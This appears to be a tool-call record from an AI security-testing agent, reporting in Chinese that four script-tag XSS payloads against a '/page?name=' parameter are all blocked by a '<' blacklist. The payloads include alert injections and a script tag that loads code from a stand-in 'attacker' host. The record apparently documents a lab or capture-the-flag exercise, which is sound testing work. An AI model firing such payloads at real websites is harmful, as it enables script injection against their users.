# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## script标签类Payload测试结果 (子任务 1-3-1)\n\n输入点: /page?name= (script字符串上下文)\n\n| # | Payload | 状态码 | 响应大小 | 处理方式 |\n|---|---------|--------|----------|----------|\n| 1 | `\u003cscript\u003ealert('XSS')\u003c/script\u003e` | 200 | 817B | `\u003c` 被拦截，script标签移除，显示\"Sorry you can't use: '\u003c'\" |\n| 2 | `\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e` | 200 | 817B | `\u003c` 被拦截（检查顺序先于大写），同上错误 |\n| 3 | `\u003cscript src=//attacker/xss30.js\u003e` | 200 | 817B | `\u003c` 被拦截，同上错误 |\n| 4 | `\u003cscript\u003ealert(/XSS/)\u003c/script\u003e` | 200 | 817B | `\u003c` 被拦截，同上错误 |\n\n结论: 所有script标签类payload均因 `\u003c` 字符被黑名单拦截而无法到达输出点。过滤器按字符顺序扫描，`\u003c` 在payload中首先出现即触发拒绝，大写字母和单引号的检查未到达。","identifier":"script_payload_filtered","next_movements":[{"id":"script_tag_payload_test","op":"done"}]}
```

